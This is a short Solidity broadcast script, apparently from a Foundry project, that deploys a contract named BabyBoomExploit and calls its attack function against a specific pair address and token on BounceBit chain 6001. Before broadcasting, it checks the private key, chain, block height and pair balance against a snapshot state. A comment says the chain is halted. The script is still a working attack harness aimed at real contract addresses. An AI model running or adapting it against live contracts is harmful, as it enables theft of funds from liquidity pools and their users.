// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {BabyBoomExploit, IERC20} from "../src/BabyBoomExploit.sol";

interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
    function deal(address, uint256) external;
}
interface IPairView {
    function swap(bool,uint256,uint256,uint256) external payable returns (uint256);
}

/// @notice Guarded script for the exact snapshot state (block 20697260) IF the chain ever resumed.
///         BounceBit Chain is permanently halted; submit.sh will not be able to get a tx included.
contract AttackScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant PAIR_0EE6 = 0x0EE6088C003c73cC072888AcdB9892b84A28664B;
    address constant TOKEN_5 = 0xe821e0367e02B09F146EF18D9F54F073ef409B75;
    uint256 constant X = 2794616079539513687;

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        require(block.chainid == 6001, "wrong chain: expected BounceBit 6001");
        require(block.number > 20697260, "BounceBit chain halted at snapshot block 20697260");
        require(PAIR_0EE6.balance == 328601900185222503, "pair state changed from snapshot");
        require(sender.balance >= X + 0.01 ether, "sender needs capital + gas");
        vm.startBroadcast(pk);
        BabyBoomExploit exploit = new BabyBoomExploit();
        exploit.attack{value: X}(PAIR_0EE6, TOKEN_5, X);
        vm.stopBroadcast();
    }
}
